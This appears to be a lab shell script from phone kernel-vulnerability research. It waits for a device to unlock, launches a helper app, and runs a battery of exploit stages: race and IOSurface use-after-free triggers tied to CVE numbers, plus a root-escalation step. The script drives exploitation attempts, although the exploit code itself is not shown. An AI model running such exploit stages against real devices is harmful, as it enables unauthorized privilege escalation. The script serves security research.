#!/bin/sh
# Wait for the MiPhone to be unlocked, then launch the helper and run the
# fixed Site-2 / ipc1race oracle (CVE-2026-112507 request-table campaign).
#
# The device lock blocks `devicectl device process launch` with BSErrorCode
# "Locked"; there is no non-interactive way to unlock.  This watcher polls the
# launch (the only unlock signal available) up to $MAX_TRIES times, and once it
# succeeds runs the oracle and stops.  Everything is host-side until unlock.
#
# Usage: lab/watch_unlock_oracle.sh [max_minutes]   (default 120)
set -u
UDID="${SPBY_UDID:-<DEVICE_UDID_14_6>}"
APP="${SPBY_APP:-com.sptm-lab.SPBYHelper2}"
MIN="${1:-120}"
MAX_TRIES=$(( MIN * 2 ))
OUT_DIR="results/krw_probe_2026-11-10e"
LOG="$OUT_DIR/unlock_oracle.log"
mkdir -p "$OUT_DIR"

log() { echo "$(date '+%Y-%m-%d %H:%M:%S') $*" >> "$LOG"; }
log "watcher start (max ${MIN}m, ${MAX_TRIES} tries)"

i=1
launched=0
while [ "$i" -le "$MAX_TRIES" ]; do
  out="$(xcrun devicectl device process launch --device "$UDID" --terminate-existing "$APP" -- -startHelper 2>&1)"
  if printf '%s' "$out" | grep -qi "Locked"; then
    if [ $(( i % 10 )) -eq 1 ]; then log "try $i: still locked"; fi
  else
    launched=1
    log "try $i: LAUNCHED (device unlocked)"
    printf '%s\n' "$out" >> "$LOG"
    break
  fi
  i=$(( i + 1 ))
  sleep 30
done

if [ "$launched" -ne 1 ]; then
  log "watcher exit: device never unlocked after ${MAX_TRIES} tries"
  exit 2
fi

# Give the app's SSH server a moment, then run the oracle battery.
sleep 8
{
  echo "==== oracle run $(date '+%Y-%m-%d %H:%M:%S') ===="
  echo "--- id ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "id" 2>&1
  echo "--- uname ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "uname" 2>&1
  echo "--- portcount ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "portcount" 2>&1
  echo "--- ipc1race 20 4 (CVE-2026-112507 request-table campaign) ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "ipc1race 20 4" 2>&1
  echo "--- iosclirace secs=12 churn=2 storm=4 sel17=24 (CVE-2026-112477 IOSurface UAF) ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "iosclirace secs=12 churn=2 storm=4 sel17=24" 2>&1
  echo "--- uid0 (stage-C/D, expected errNoKernelPrimitive) ---"
  python3 lab/spby_remote.py --host 127.0.0.1 run "uid0" 2>&1
} >> "$LOG" 2>&1
log "oracle complete; see $LOG"
exit 0
